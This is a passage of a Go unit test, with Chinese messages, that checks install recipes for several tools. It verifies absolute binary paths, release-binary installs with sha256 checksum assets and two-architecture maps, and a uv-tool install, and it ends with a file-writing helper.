	for _, id := range []string{"ai-stationd", "orca", "magpie", "openviking"} {
		cands := set.Recipes[id].Detect.Binaries
		hasPath := false
		for _, c := range cands {
			if strings.Contains(c, "/") {
				hasPath = true
			}
		}
		if !hasPath {
			t.Fatalf("%s 缺少绝对路径候选（只能靠 PATH，unit 环境一换就假阴性）：%+v", id, cands)
		}
	}

	// 安装方式：orca / magpie 走公开 release（带 sha256 校验），openviking 走 uv-tool
	for _, c := range []struct {
		id, repo, asset, checksum string
	}{
		{id: "orca", repo: "stablyai/orca", asset: "orca-server-linux-{arch}.tar.gz", checksum: "orca-server-sha256sums.txt"},
		{id: "magpie", repo: "yetone/magpie", asset: "magpie-cli-linux-{arch}", checksum: "SHA256SUMS"},
	} {
		steps := set.Recipes[c.id].Install
		if len(steps) != 1 || steps[0].Installer != InstallerReleaseBinary {
			t.Fatalf("%s 应走 release-binary：%+v", c.id, steps)
		}
		s := steps[0]
		if s.Repo != c.repo || s.Asset != c.asset || s.SHA256Asset != c.checksum {
			t.Fatalf("%s 的 repo/asset/sha256Asset 不对：%+v", c.id, s)
		}
		if s.ArchMap["amd64"] == "" || s.ArchMap["arm64"] == "" {
			t.Fatalf("%s 的 archMap 必须覆盖双架构：%+v", c.id, s.ArchMap)
		}
		if allManual(steps) {
			t.Fatalf("%s 能被无人值守安装，不该算人工", c.id)
		}
	}
	// tar 里的可执行文件与解包方式必须写进 notes（版本号顶层目录的坑不能只记在 PR 里）
	if !strings.Contains(set.Recipes["orca"].Install[0].Notes, "strip-components") {
		t.Fatalf("orca 的顶层目录带版本号，notes 必须写清解包要剥一层：%+v", set.Recipes["orca"].Install[0])
	}
	if set.Recipes["magpie"].Install[0].Format != "bin" {
		t.Fatalf("magpie 是裸二进制，format 应为 bin：%+v", set.Recipes["magpie"].Install[0])
	}
	ov := set.Recipes["openviking"].Install
	if len(ov) != 1 || ov[0].Installer != InstallerUVTool || ov[0].Package != "openviking" {
		t.Fatalf("openviking 应走 uv-tool 装 openviking：%+v", ov)
	}
}

func writeFile(t *testing.T, path, body string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatalf("建目录失败：%v", err)
	}
	if err := os.WriteFile(path, []byte(body), 0o644); err != nil {
		t.Fatalf("写文件失败：%v", err)
	}
}
